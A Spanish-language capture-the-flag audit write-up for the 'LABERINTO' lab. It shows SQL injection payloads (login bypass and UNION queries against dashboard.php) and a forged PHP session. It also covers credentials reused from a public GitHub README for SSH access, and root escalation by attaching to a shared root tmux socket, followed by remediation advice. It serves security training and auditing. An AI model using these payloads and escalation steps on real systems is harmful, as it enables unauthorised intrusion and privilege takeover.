# LABERINTO — Writeup de auditoría

**Laboratorio:** LABERINTO  
**Dificultad:** Insane (Insano)  
**Categoría:** Web Exploit / OSINT / Escalada de privilegios  
**Plataforma:** Whoami-Labs  
**Objetivo:** `172.17.0.2`  
**Autor:** chifay  
**Fecha:** 17 de diciembre de 2026  
**Flags:** `user{********}` / `root{********}`

> **Nota de publicación:** las contraseñas y el contenido de las flags han sido redactados en este documento y difuminados en las capturas. Los logs completos no se publican porque contienen secretos.

---

## Resumen ejecutivo

La instancia auditada expone tres servicios: **FTP (21)**, **SSH (22)** y **HTTP (80)**. El sitio web es un portal corporativo de CyberShield Consulting con un panel interno oculto en `/panel/`.

El análisis confirmó **SQL Injection** en el código del panel, tanto en el login (`index.php`) como en la búsqueda del dashboard (`dashboard.php`). Sin embargo, la cadena prevista del laboratorio —bypass de login por SQLi, volcado de la tabla `usuarios`, enumeración de un FTP lleno de carpetas y pista hacia OSINT— **no es ejecutable en esta instancia** por dos defectos de provisión:

1. El script de inicialización crea la tabla `ainanzas` pero ejecuta `INSERT INTO finanzas` (nombre incorrecto). El cliente `mysql` aborta el lote y nunca se crean `ventas`, `inventario` ni `usuarios`. El login consulta precisamente `usuarios`, por lo que **todas** las inyecciones fallan antes de evaluar la autenticación y el formulario siempre devuelve `Credenciales incorrectas.`
2. La cuenta FTP `admin` tiene su home configurado en `/home/admin/ftp`, pero ese directorio nunca se crea. El login FTP responde `331` y luego `500 OOPS: cannot change directory:/home/admin/ftp`. El laberinto de carpetas y la pista asociada no existen.

La ruta que sí permitió continuar fue **OSINT sobre repositorios públicos de la plataforma**: la página oficial enlaza el perfil de GitHub `Cyberdark-Security`, que sigue a la cuenta de soporte `soportewhoamilabs`; el README de su repositorio `database` contiene credenciales de ejemplo que coinciden con la cuenta SSH `admin_user` de esta instancia. Con acceso SSH se obtuvo la flag de usuario y, tras enumerar el sistema, se identificó un **socket tmux compartido propiedad de root** al que el grupo `admin_user` puede conectarse. La sesión `root_session` se ejecuta bajo el servidor tmux de root; adjuntarse a ella proporciona una shell con `uid=0` y permite leer la flag de root.

Como validación adicional posterior a la explotación, se accedió a `dashboard.php` con una sesión PHP preparada y se confirmó la SQLi `UNION` sobre `search`, incluida la ausencia de la tabla `usuarios` (`ERROR 1146`). Esta validación demuestra que la inyección del panel es real, pero no constituye un vector de acceso inicial en este despliegue.

| Fase prevista | Estado en esta instancia |
|---|---|
| SQLi en login → bypass y volcado de `usuarios` | Bloqueada: la tabla `usuarios` no existe |
| FTP con laberinto de carpetas → pista | Bloqueada: `/home/admin/ftp` no existe |
| OSINT a partir de la pista | No disponible por el fallo anterior; se localizaron credenciales reutilizadas en un repositorio público de la plataforma |
| Acceso SSH | Completado con credenciales OSINT |
| Escalada por socket tmux | Completada: shell root y flag de root |

**Flags obtenidas:**

```text
user{********}
root{********}
```

---

## 1. Enumeración

### 1.1 Descubrimiento de puertos y servicios

Se realizó un escaneo completo de puertos TCP con detección de versiones y scripts por defecto:

```bash
nmap -sV -sC -Pn -p- --min-rate 3000 -oN logs/01_nmap.txt 172.17.0.2
```

**Resultado:** únicamente tres puertos abiertos.

```text
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u10 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.67 ((Debian))
```

![Escaneo de puertos y servicios](evidencias/01_nmap.png)

El escaneo completo quedó registrado en `logs/01_nmap.txt`; para la evidencia visual se repitió un escaneo dirigido a los tres puertos abiertos (`logs/01_nmap_services.txt`).

### 1.2 Identificación de tecnologías y contenido web

La huella del servicio HTTP se obtuvo con `whatweb` y una revisión del HTML principal:

```bash
whatweb -a 1 --color=never http://172.17.0.2/
curl -s http://172.17.0.2/ | grep -oE '<a href="panel/"[^>]*>|<h3>(Marcus|Elena|Jordan)[^<]+'
```

**Resultado:**

- Apache `2.4.67` sobre Debian.
- Título: `CyberShield Consulting | Seguridad Ofensiva`.
- Nombres visibles en la página: `Marcus V.`, `Elena S.`, `Jordan P.`
- En el pie de página existe un enlace oculto con texto y color transparentes:

```html
<a href="panel/" style="color: transparent; user-select: none;">.</a>
```

![Reconocimiento web y enlace oculto al panel](evidencias/02_web_recon.png)

El enlace lleva al panel interno en `http://172.17.0.2/panel/`.

### 1.3 Enumeración del panel

Se enumeraron archivos y directorios bajo `/panel/` con `ffuf` y el diccionario `raft-small-files.txt`:

```bash
WF=/usr/share/seclists/Discovery/Web-Content/raft-small-files.txt
ffuf -u http://172.17.0.2/panel/FUZZ -w $WF -e .php -mc 200,302 -s 2>/dev/null \
  | grep -E '\.php$' | sort | tee logs/03_panel_enum.txt
```

**Archivos encontrados:**

```text
dashboard.php
index.php
logout.php
```

El formulario de acceso se confirmó con:

```bash
curl -s http://172.17.0.2/panel/ | grep -E '<title>|<input|<form'
```

```html
<title>CyberShield | Panel Interno</title>
<form method="POST">
<input type="text" name="username" placeholder="Usuario" required>
<input type="password" name="password" placeholder="Contraseña" required>
```

![Enumeración del panel y formulario de login](evidencias/03_panel_enum.png)

No se identificaron otros paneles, copias de respaldo, archivos de configuración expuestos ni parámetros adicionales en la superficie web.

---

## 2. Panel web y SQL Injection

### 2.1 Código vulnerable

Tras obtener acceso al sistema se revisó el código PHP del panel. La consulta del login se construye por concatenación directa de la entrada del usuario:

```php
$username = $_POST['username'];
$password = $_POST['password'];

$query = "SELECT * FROM usuarios WHERE username = '$username' AND password = '$password'";
$result = $conn->query($query);

if ($result && $result->num_rows > 0) {
    $user_data = $result->fetch_assoc();
    $_SESSION['logged_in'] = true;
    $_SESSION['username'] = $user_data['username'];
    header("Location: dashboard.php");
    exit();
} else {
    $error = "Credenciales incorrectas.";
}
```

Además, `mysqli_report(MYSQLI_REPORT_OFF)` desactiva las excepciones de MySQLi, de modo que los errores de SQL no se muestran y el flujo cae siempre en el mensaje genérico.

```bash
grep -n "query =" /var/www/html/panel/index.php /var/www/html/panel/dashboard.php
```

```text
/var/www/html/panel/index.php:14:        $query = "SELECT * FROM usuarios WHERE username = '$username' AND password = '$password'";
/var/www/html/panel/dashboard.php:24:    $query = "SELECT id, nombre, departamento, email FROM empleados WHERE nombre = '" . $search . "'";
```

![Consultas SQL vulnerables en el código PHP](evidencias/08_php_source_queries.png)

La segunda consulta, correspondiente a la búsqueda del dashboard, también concatena directamente el parámetro `search`.

### 2.2 Pruebas de bypass de autenticación y UNION

Se probaron payloads clásicos de bypass y de `UNION SELECT`, tanto en `username` como en `password`:

```bash
U=http://172.17.0.2/panel/index.php
for p in "admin'-- -" "' OR 1=1-- -" "' UNION SELECT 1,2,3,4-- -"; do
  curl -s -o /dev/null -w "$p -> %{http_code} %{size_download}B\n" \
    --data-urlencode "username=$p" -d password=x $U
done
```

**Resultado:** todas las peticiones devolvieron exactamente lo mismo:

```text
admin'-- - -> 200 698B
' OR 1=1-- - -> 200 698B
' UNION SELECT 1,2,3,4-- - -> 200 698B
```

![Payloads de bypass y UNION sin efecto](evidencias/04_login_sqli_fail.png)

Se amplió la prueba a 82 payloads (`logs/login_payload_tests.txt`), variantes ofuscadas (`scripts/test_obfuscated.py`), inyecciones time-based (`logs/time_test.txt`, `logs/time_test2.txt`) y `sqlmap` sobre ambos parámetros (`logs/sqlmap_login.txt`). Ninguna petición obtuvo sesión, redirección a `dashboard.php` ni diferencia de tiempo apreciable; todas devolvieron `HTTP 200` con 698 bytes y el texto `Credenciales incorrectas.`

### 2.3 Causa raíz: provisión incompleta de la base de datos

El script de inicialización del contenedor es visible en `/proc/8/cmdline`. En él se observa la creación de las tablas y la inserción de datos:

```bash
tr '\0' ' ' < /proc/8/cmdline | grep -oE 'CREATE TABLE [a-z]+|\("admin", "[^"]+"'
```

```text
CREATE TABLE empleados
CREATE TABLE ainanzas
CREATE TABLE ventas
CREATE TABLE inventario
CREATE TABLE usuarios
("admin", "<FTP_PASSWORD>"
```

Sin embargo, la secuencia real del script contiene un error de nombre de tabla:

```sql
CREATE TABLE ainanzas (...);

INSERT INTO finanzas (mes, ingresos, gastos) VALUES (...);
```

La tabla creada se llama `ainanzas`, pero la inserción apunta a `finanzas`. El cliente `mysql` ejecuta el lote sin `--force`, por lo que **aborta en esa sentencia** y no llega a crear `ventas`, `inventario` ni `usuarios`.

La comprobación directa contra MariaDB confirma el estado:

```bash
mysql -h 127.0.0.1 -u guest -p'<DB_PASSWORD>' corporate_db -e 'SHOW TABLES; SELECT * FROM usuarios;'
```

```text
Tables_in_corporate_db
ainanzas
empleados
--------------
SELECT * FROM usuarios
--------------

ERROR 1146 (42S02) at line 1: Table 'corporate_db.usuarios' doesn't exist
```

![Estado real de la base de datos: solo empleados y ainanzas](evidencias/09_db_ftp_state.png)

Consecuencias:

- La tabla `usuarios` **no existe**, por lo que la consulta del login falla siempre antes de evaluar las condiciones.
- `$result` es `false`, el bloque de autenticación no se ejecuta y el formulario devuelve `Credenciales incorrectas.` con `HTTP 200`.
- Tampoco existen `ventas` ni `inventario`; y el dashboard permite `finanzas` en su lista blanca, aunque la tabla real se llama `ainanzas`. El panel queda parcialmente inoperativo incluso con una sesión válida.

Por este motivo, el bypass de autenticación por SQLi descrito en el reto no es explotable en esta instancia. No se trata de un WAF ni de una mitigación: la tabla objetivo no fue creada.

### 2.4 Validación de la SQLi en `dashboard.php`

Aunque el login no permite autenticarse, la consulta de búsqueda del dashboard sí es inyectable. Para validarla se preparó, ya con acceso root, un archivo de sesión PHP para el usuario `admin`:

```text
/var/lib/php/sessions/sess_auditlab123456
contenido: logged_in|b:1;username|s:5:"admin";
propietario: www-data:www-data
permisos: 600
```

La instancia tiene `session.use_strict_mode=Off`, por lo que PHP acepta un identificador de sesión que no ha generado; el archivo se creó con propietario `www-data` para que Apache pudiera abrirlo.

Con la cookie `PHPSESSID=auditlab123456` se accedió a `dashboard.php` y se inyectó una consulta `UNION` en `search`:

```bash
SID=auditlab123456
URL=http://172.17.0.2/panel/dashboard.php
curl -s -b "PHPSESSID=$SID" -G $URL \
  --data-urlencode "search=zzz' UNION SELECT 1,user(),database(),version()-- -" \
  | grep -oE '<td>[^<]+' | sed 's/<td>//' | paste -sd'|'
```

**Resultado:**

```text
1|guest@localhost|corporate_db|10.11.14-MariaDB-0+deb12u2
```

![SQL Injection UNION en dashboard.php](evidencias/13_dashboard_union.png)

La enumeración de tablas mediante la misma inyección devolvió únicamente las tablas existentes:

```bash
curl -s -b "PHPSESSID=$SID" -G $URL \
  --data-urlencode "search=zzz' UNION SELECT 1,GROUP_CONCAT(table_name),2,3 FROM information_schema.tables WHERE table_schema='corporate_db'-- -" \
  | grep -oE '<td>[^<]+' | sed 's/<td>//' | paste -sd'|'
```

```text
1|empleados,ainanzas|2|3
```

Y al intentar leer `usuarios` se obtiene el mismo error de tabla inexistente:

```bash
curl -s -b "PHPSESSID=$SID" -G $URL \
  --data-urlencode "search=zzz' UNION SELECT 1,username,password,rol FROM usuarios-- -" \
  -o /tmp/u.html
sed "s/&#039;/'/g" /tmp/u.html | grep -oE 'Table[^<]+'
```

```text
Table 'corporate_db.usuarios' doesn't exist
```

![Error de tabla usuarios desde la SQLi del dashboard](evidencias/14_missing_usuarios.png)

Esta prueba se realizó **después** de obtener root y de preparar el archivo de sesión; no se presenta como acceso inicial. Su valor es confirmar que la inyección del panel es real y que el único impedimento para la cadena original es la ausencia de la tabla `usuarios`.

---

## 3. FTP: credenciales válidas, contenido inexistente

El servicio FTP es `vsftpd 3.0.3`, con `anonymous_enable=NO`, `local_enable=YES`, `chroot_local_user=YES` y `write_enable=NO`.

La cuenta `admin` está configurada con home `/home/admin/ftp`:

```text
admin:x:1000:1000::/home/admin/ftp:/bin/bash
```

La contraseña `<FTP_PASSWORD>` aparece en el script de inicialización (sección 5; obtenida tras el acceso SSH, no mediante la SQLi del login). Al intentar autenticarse:

```bash
curl -sS -v ftp://172.17.0.2/ --user 'admin:<FTP_PASSWORD>' 2>&1 \
  | grep -E 'Trying|^< (220|331|500|530)|Access denied'
```

```text
*   Trying 172.17.0.2:21...
< 220 (vsFTPd 3.0.3)
< 331 Please specify the password.
< 500 OOPS: cannot change directory:/home/admin/ftp
* Access denied: 500
curl: (67) Access denied: 500
```

![Login FTP de admin falla por home inexistente](evidencias/10_ftp_chroot_error.png)

El directorio `/home/admin/ftp` no existe; `/home/admin` solo contiene los archivos de perfil. `/srv/ftp` está vacío. El script de inicialización ejecuta `usermod -d /home/admin/ftp admin`, pero nunca crea el directorio ni copia el laberinto de carpetas.

El demonio FTP sí funciona para otras cuentas locales con home existente. Con las credenciales de `admin_user` obtenidas mediante OSINT en un repositorio público (sección 4) se obtiene acceso y se lista su home, que únicamente contiene `user.txt`:

```bash
curl -sS -v ftp://172.17.0.2/ --user 'admin_user:<PASSWORD>' 2>&1 \
  | grep -E 'Trying|^< (220|331|230|257|229|150|226)|user.txt'
```

```text
< 220 (vsFTPd 3.0.3)
< 331 Please specify the password.
< 230 Login successful.
< 257 "/" is the current directory
< 229 Entering Extended Passive Mode (|||30570|)
< 150 Here comes the directory listing.
< 226 Directory send OK.
-r--------    1 1001     1001           34 May 23  2026 user.txt
```

![FTP funcional para admin_user, sin laberinto](evidencias/15_ftp_admin_user_home.png)

No hay directorios del reto ni pista alguna. La cadena prevista **SQLi → volcado de `usuarios` → FTP → pista → OSINT** queda interrumpida en el primer y en el tercer paso por defectos de despliegue.

---

## 4. OSINT en repositorios públicos y acceso SSH

La página oficial del laboratorio identifica a Whoami-Labs y, en su bloque JSON-LD, enlaza el perfil de GitHub `Cyberdark-Security`. El enlace se extrajo con:

```bash
curl -4 -s -m 8 https://whoami-labs.com/laboratorios/laberinto \
  | grep -o 'https://github.com/Cyberdark-Security' | head -1
```

```text
https://github.com/Cyberdark-Security
```

Al revisar la actividad pública de ese perfil se comprobó que sigue a la cuenta `soportewhoamilabs`. Esa cuenta se presenta como «Sitio oficial repositorios whoami-labs», declara la organización `whoami-labs` y mantiene el repositorio `database`, cuyo README se identifica como «Repositorio Base de datos Whoami-labs»:

```bash
curl -4 -s -m 8 'https://github.com/soportewhoamilabs?tab=followers' \
  | grep -o 'href="/Cyberdark-Security"' | head -1

curl -4 -s -m 8 https://github.com/soportewhoamilabs \
  | grep -oE 'Sitio oficial repositorios whoami-labs|Organization: whoami-labs' | sort -u

curl -4 -s -m 8 https://raw.githubusercontent.com/soportewhoamilabs/database/main/README.md \
  | head -2
```

```text
href="/Cyberdark-Security"
Organization: whoami-labs
Sitio oficial repositorios whoami-labs
# database
Repositorio Base de datos Whoami-labs
```

![Repositorio público de Whoami-Labs identificado mediante OSINT](evidencias/05_osint_repo.png)

El README del repositorio contiene un ejemplo de conexión a MySQL con las credenciales escritas directamente en el código:

```bash
curl -4 -s -m 8 https://raw.githubusercontent.com/soportewhoamilabs/database/main/README.md \
  | grep -nE 'Base de datos|^[$](username|password)'
```

```text
2:Repositorio Base de datos Whoami-labs
6:$username   = "admin_user";   // Usuario seteado directamente
7:$password   = "<PASSWORD>"; // Contraseña seteada directamente
```

![Credenciales de ejemplo halladas en el README del repositorio](evidencias/06_osint_ssh_creds.png)

Las credenciales se validaron contra SSH:

```bash
sshpass -p '<PASSWORD>' ssh admin_user@172.17.0.2
```

```text
Linux laberinto 7.2.15+kali-amd64 #1 SMP PREEMPT_DYNAMIC Kali 7.2.15-1kali1 (2026-11-03) x86_64
```

Una vez dentro:

```bash
id; hostname; cat ~/user.txt; echo
```

```text
uid=1001(admin_user) gid=1001(admin_user) groups=1001(admin_user)
laberinto
user{********}
```

![Acceso SSH y flag de usuario](evidencias/07_ssh_user_flag.png)

**Nota metodológica:** la pista que debía obtenerse del FTP no estaba disponible porque el laberinto no existe en esta instancia (sección 3). La ruta seguida fue OSINT sobre repositorios públicos de la propia plataforma: la credencial de ejemplo del repositorio `soportewhoamilabs/database` resultó válida en el host auditado. No se obtuvo la contraseña desde el FTP ni se recorrió la cadena de pistas original; se documenta la desviación y se continúa con el acceso que sí fue posible.

---

## 5. Post-explotación y enumeración interna

Con la shell de `admin_user` se revisó el código del panel (sección 2.1) y el estado del sistema. El script de inicialización completo, leído desde `/proc/8/cmdline`, revela:

- Creación de la base `corporate_db` y de las tablas `empleados` y `ainanzas`.
- El error `INSERT INTO finanzas` que aborta el lote.
- Creación de un usuario MariaDB de solo `SELECT` con contraseña débil (redactada).
- Credenciales en texto claro para varios usuarios, incluida la cuenta FTP `admin:<FTP_PASSWORD>`.
- `usermod -d /home/admin/ftp admin` sin crear el directorio.
- Creación de `/var/shared_tmux`, del socket `socket_admin` y de una sesión tmux llamada `root_session` ejecutando `top` como root.
- Un wrapper SUID de `nmap` en `/usr/local/bin/nmap`.

La enumeración de la base confirma que solo existen `empleados` y `ainanzas`; `usuarios`, `ventas` e `inventario` no fueron creadas. También se comprobó que `cron` no está en ejecución, que `/opt/backup.sh` es escribible por cualquier usuario (`777`) y que el directorio del panel es `777`:

```bash
pgrep -a cron || echo "cron no esta en ejecucion"
ls -la /opt/backup.sh /etc/cron.d/backup /usr/local/bin/nmap
ls -ld /var/www/html/panel /var/lib/php/sessions
```

```text
cron no esta en ejecucion
-rw-r--r-- 1 root root 30 Dec 17 15:00 /etc/cron.d/backup
-rwxrwxrwx 1 root root 57 Dec 17 15:00 /opt/backup.sh
-rwsr-xr-x 1 root root 84 Dec 17 15:00 /usr/local/bin/nmap
drwxrwxrwx 2 root root 4096 May 20  2026 /var/www/html/panel
drwx-wx-wt 1 root root 2002944 Dec 17 15:47 /var/lib/php/sessions
```

El wrapper SUID de `nmap` no es explotable: solo imprime un banner y ejecuta `/usr/bin/nmap.real "$@"`; no ofrece modo interactivo ni lectura de archivos. Es un señuelo, no una vía de escalada. Además, `/var/log/ftp` no existe, por lo que `/opt/backup.sh` fallaría aunque el demonio cron estuviera activo.

---

## 6. Escalada de privilegios: socket tmux compartido

La enumeración de procesos y del sistema de archivos mostró una configuración anómala:

```bash
pgrep -a tmux; pgrep -a top
ls -la /var/shared_tmux
ss -xl | grep tmux
tmux -S /var/shared_tmux/socket_admin ls
```

```text
326 tmux -S /var/shared_tmux/socket_admin new-session -d -s root_session /bin/bash
331 top
total 12
drwxrwx--- 2 root admin_user 4096 Dec 17 15:00 .
drwxr-xr-x 1 root root       4096 Dec 17 15:00 ..
srw-rw---- 1 root admin_user    0 Dec 17 15:00 socket_admin
---
u_str LISTEN 0 128 /var/shared_tmux/socket_admin 42568 * 0
root_session: 1 windows (created Thu Dec 17 15:00:06 2026)
```

![Socket tmux compartido con sesión root](evidencias/11_tmux_socket.png)

El servidor tmux fue lanzado por root durante la inicialización. El socket y el directorio pertenecen a `root:admin_user` con permisos `770`, y el script además ejecuta `tmux server-access -a admin_user`. Cualquier miembro del grupo `admin_user` puede conectarse al servidor y adjuntarse a la sesión `root_session`, que se ejecuta con los privilegios del servidor: **root**.

```bash
tmux -S /var/shared_tmux/socket_admin attach -t root_session
```

Dentro de la sesión se estaba ejecutando `top`; al salir con `q` queda la shell de root. Se confirmó la identidad y se leyó la flag:

```bash
id; echo; cat /root/root.txt; echo; ls -la /root/root.txt
```

```text
uid=0(root) gid=0(root) groups=0(root)

root{********}
-r-------- 1 root root 37 May 23  2026 /root/root.txt
```

![Shell root mediante tmux y flag de root](evidencias/12_tmux_root_flag.png)

La escalada no requiere exploit de kernel ni binario SUID: es una consecuencia directa de compartir un servidor tmux de root con un grupo de usuarios no privilegiados.

---

## 7. Impacto y hallazgos adicionales

### 7.1 Impacto

Un atacante que obtenga credenciales SSH válidas —en este caso, mediante OSINT sobre un repositorio público de la plataforma— puede:

- Acceder al sistema como `admin_user` y leer la flag de usuario.
- Leer el script de inicialización y obtener credenciales en texto claro de base de datos y FTP.
- Adjuntarse a la sesión tmux de root y obtener **control total del sistema**.
- Leer `/root/root.txt` y comprometer cualquier secreto o configuración del host.

La combinación de secretos en la línea de comandos, un socket tmux de root compartido y permisos `777` en el panel convierte un acceso de usuario en un compromiso completo.

### 7.2 Hallazgos adicionales

| Hallazgo | Detalle | Riesgo |
|---|---|---|
| Tabla `usuarios` ausente | `INSERT INTO finanzas` aborta el lote de inicialización | La cadena SQLi/FTP del reto no funciona; el login siempre falla |
| Home FTP inexistente | `usermod -d /home/admin/ftp admin` sin `mkdir` | La cuenta FTP del reto no puede autenticarse |
| Cron inactivo y backup roto | `/opt/backup.sh` escribible por todos, entrada en `/etc/cron.d/backup`, cron inactivo y `/var/log/ftp` inexistente | Escalada latente a root si se activa cron; el backup falla aunque se active |
| Socket tmux de root compartido | `/var/shared_tmux/socket_admin` con grupo `admin_user` y `server-access` | Escalada directa a root |
| Credenciales reutilizadas en repositorio público | El README de `soportewhoamilabs/database` incluye `admin_user` y una contraseña de ejemplo válida por SSH | Exposición de acceso remoto y reutilización de secretos |
| Directorio y PHP del panel `777` | `/var/www/html/panel` y archivos `-rwxrwxrwx` | Cualquier usuario local puede modificar la aplicación y ejecutar código como `www-data` |
| Secretos en `/proc/8/cmdline` | Credenciales de DB/FTP y diseño interno legibles por cualquier usuario | Exposición de credenciales y facilitación de movimiento lateral |
| SUID `nmap` señuelo | Wrapper que solo ejecuta `/usr/bin/nmap.real` | No explotable, pero superficie innecesaria |
| Sesiones PHP débiles | Directorio `drwx-wx-wt`, `session.use_strict_mode=Off`, cookies `HttpOnly`/`Secure` desactivadas | Riesgo de fijación/manipulación de sesión si se combina con escritura local |
| Credenciales en texto claro | Usuarios de MariaDB y FTP con contraseñas directas | Reutilización y compromiso de otros servicios |

---

## 8. Remediación

1. **Corregir la inicialización de la base de datos:** cambiar `INSERT INTO finanzas` por `INSERT INTO ainanzas`, validar el esquema al arrancar y hacer que el script falle de forma visible si falta una tabla. Actualizar la lista blanca de `dashboard.php` para que coincida con las tablas reales (`ainanzas`, no `finanzas`).
2. **Eliminar la SQLi:** usar consultas preparadas con `PDO` o `mysqli` en `index.php` y `dashboard.php`. No concatenar nunca `username`, `password` ni `search`.
3. **Gestionar contraseñas correctamente:** almacenar hashes con `password_hash()` (Argon2id o bcrypt) y verificar con `password_verify()`; no guardar contraseñas en texto claro en la base ni en scripts.
4. **Endurecer las sesiones:** regenerar el ID tras el login, activar `session.use_strict_mode=1`, usar cookies `HttpOnly`, `Secure` y `SameSite`, y restringir `/var/lib/php/sessions` a `700` con propietario `www-data`.
5. **Reparar el FTP:** crear `/home/admin/ftp` con propietario y permisos correctos, poblar el contenido previsto y validar el login de `admin`; considerar SFTP en lugar de FTP y mantener `write_enable=NO`.
6. **Eliminar el acceso root por tmux:** el socket debe ser `700 root:root` y no debe existir una sesión interactiva de root compartida. Si se necesita una tarea administrativa, usar un servicio concreto con `sudo` restringido y sin shell interactiva.
7. **Corregir permisos:** quitar `777` de `/var/www/html/panel`, de los archivos PHP y de `/opt/backup.sh`; dejar el script de backup en `755 root:root` y ejecutarlo solo si el demonio cron está activo y monitorizado. Crear `/var/log/ftp` si el backup lo necesita.
8. **Eliminar el SUID innecesario:** retirar el bit SUID de `/usr/local/bin/nmap` y restaurar el binario original si no se usa el wrapper.
9. **Proteger secretos:** no pasar contraseñas por la línea de comandos; usar variables de entorno o archivos con permisos `600`; restringir la visibilidad de `/proc` (`hidepid`) y rotar todas las credenciales expuestas.
10. **Revisar la publicación OSINT:** no reutilizar credenciales de ejemplos en repositorios públicos ni publicar cuentas activas de la plataforma; emplear credenciales ficticias en los ejemplos y rotar cualquier secreto expuesto.
11. **Monitorización:** alertar sobre intentos de login fallidos, uso de `UNION`/`SLEEP`, accesos a `/proc/*/cmdline`, conexiones al socket tmux y cambios en archivos del panel.

---

## 9. Evidencias y artefactos

### 9.1 Capturas de terminal

| Evidencia | Descripción |
|---|---|
| `evidencias/01_nmap.png` | Escaneo de puertos y versiones |
| `evidencias/02_web_recon.png` | WhatWeb, nombres y enlace oculto a `/panel/` |
| `evidencias/03_panel_enum.png` | Enumeración del panel y formulario de login |
| `evidencias/04_login_sqli_fail.png` | Payloads de bypass/UNION sin efecto |
| `evidencias/05_osint_repo.png` | Repositorio público de Whoami-Labs identificado mediante OSINT |
| `evidencias/06_osint_ssh_creds.png` | Credenciales de ejemplo halladas en el README del repositorio |
| `evidencias/07_ssh_user_flag.png` | Acceso SSH, identidad y flag de usuario |
| `evidencias/08_php_source_queries.png` | Consultas SQL vulnerables en el código PHP |
| `evidencias/09_db_ftp_state.png` | Tablas existentes y error de `usuarios` |
| `evidencias/10_ftp_chroot_error.png` | Fallo de login FTP de `admin` por home inexistente |
| `evidencias/11_tmux_socket.png` | Socket tmux compartido y sesión `root_session` |
| `evidencias/12_tmux_root_flag.png` | Shell root y flag de root |
| `evidencias/13_dashboard_union.png` | SQLi UNION en `dashboard.php` |
| `evidencias/14_missing_usuarios.png` | Error de tabla `usuarios` desde el dashboard |
| `evidencias/15_ftp_admin_user_home.png` | FTP funcional para `admin_user`, sin laberinto |
| `evidencias/16_flag_validation.png` | Validación de las flags de usuario y root en la plataforma |

Las capturas con datos sensibles están redactadas; el resto no contiene secretos. Las versiones sin redactar permanecen en el entorno privado de auditoría.

### 9.2 Scripts

- `scripts/test_login.py` — pruebas de payloads de bypass en login.
- `scripts/test_obfuscated.py` — variantes ofuscadas y time-based.
- `scripts/test_union_cols.py` — búsqueda del número de columnas.
- `scripts/time_test.py`, `scripts/time_test2.py` — pruebas de inyección temporal.
- `scripts/test_creds.py` — prueba de credenciales comunes.
- `scripts/test_sqli_union.py` — pruebas de `UNION SELECT`.
- `scripts/test_widebyte.py` — variantes de codificación.

Los logs completos de la auditoría permanecen en el entorno privado y no se publican porque contienen credenciales, hashes, flags y otra información sensible.

---

## 10. Conclusión

El laboratorio presenta una cadena de explotación bien definida en su diseño, pero la instancia auditada no la reproduce: el error `INSERT INTO finanzas` deja la base sin la tabla `usuarios` y sin las tablas `ventas`/`inventario`, mientras que la cuenta FTP `admin` carece de su directorio home. La SQLi del login existe en el código, pero no puede explotarse porque la consulta falla antes de evaluar la autenticación.

La superficie que sí quedó expuesta permitió continuar: un repositorio público de la plataforma (`soportewhoamilabs/database`) contenía credenciales de ejemplo que resultaron válidas por SSH; con acceso como `admin_user` se obtuvo la flag de usuario y se descubrió el socket tmux de root compartido, que condujo a una shell con `uid=0` y a la flag de root.

Las flags recuperadas son:

```text
user{********}
root{********}
```

La plataforma aceptó ambas cadenas al finalizar el laboratorio (valores redactados):

![Validación de las flags en la plataforma](evidencias/16_flag_validation.png)

La causa raíz del compromiso final no es una vulnerabilidad de memoria ni un exploit complejo, sino una **mala configuración de privilegios**: un servidor tmux de root accesible por un grupo de usuarios no privilegiados. Corregir esa configuración, la provisión de la base de datos y los permisos de archivos eliminaría la vía de escalada y restauraría la cadena prevista del laboratorio.
